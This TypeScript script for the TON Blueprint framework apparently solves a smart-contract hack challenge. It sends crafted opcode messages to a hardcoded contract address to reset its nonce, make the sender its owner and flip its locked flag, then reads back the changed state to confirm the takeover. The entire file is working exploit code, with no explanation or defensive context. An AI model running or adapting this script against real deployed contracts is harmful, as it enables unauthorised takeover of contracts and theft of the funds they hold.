import '@ton/test-utils';
import { Address, beginCell, Contract, ContractProvider, toNano, TupleBuilder } from '@ton/core';
import { NetworkProvider } from '@ton/blueprint';

export async function run(provider: NetworkProvider) {
    const sender = provider.sender();
    if (!sender.address) throw new Error('Sender address is required');

    const hackAddress = Address.parse('EQBnoc99T7DOSU3V7obUOI7dfquOo-2HjWnNez2h4ErNRy45');

    const changeNonceBody = beginCell().storeUint(0x8caa87bd, 32).storeUint(9999, 32).endCell();
    await sender.send({ value: toNano('0.01'), to: hackAddress, body: changeNonceBody });

    const changeOwnerBody = beginCell().storeUint(0xf1eef33c, 32).storeAddress(sender.address).endCell();
    await sender.send({ value: toNano('0.01'), to: hackAddress, body: changeOwnerBody });


    const changeLockedBody = beginCell().storeUint(0xf0fd50bb, 32).endCell();
    await sender.send({value: toNano('0.01'), to: hackAddress, body: changeLockedBody })

    const hackContract = provider.open(HackContract.fromAddress(hackAddress));

    console.log('is locked?', await hackContract.getLocked());
    console.log('nonce', await hackContract.getNonce());
    console.log('owner', await hackContract.getOwner());
}

export class HackContract implements Contract {
    static fromAddress(address: Address) {
        return new HackContract(address);
    }

    readonly address: Address;

    private constructor(address: Address) {
        this.address = address;
    }

    async getLocked(provider: ContractProvider) {
        let builder = new TupleBuilder();
        let source = (await provider.get('locked', builder.build())).stack;
        return source.readBoolean();
    }

    async getNonce(provider: ContractProvider) {
        let builder = new TupleBuilder();
        let source = (await provider.get('nonce', builder.build())).stack;
        return source.readBigNumber();
    }

    async getOwner(provider: ContractProvider) {
        let builder = new TupleBuilder();
        let source = (await provider.get('owner', builder.build())).stack;
        return source.readAddress();
    }
}
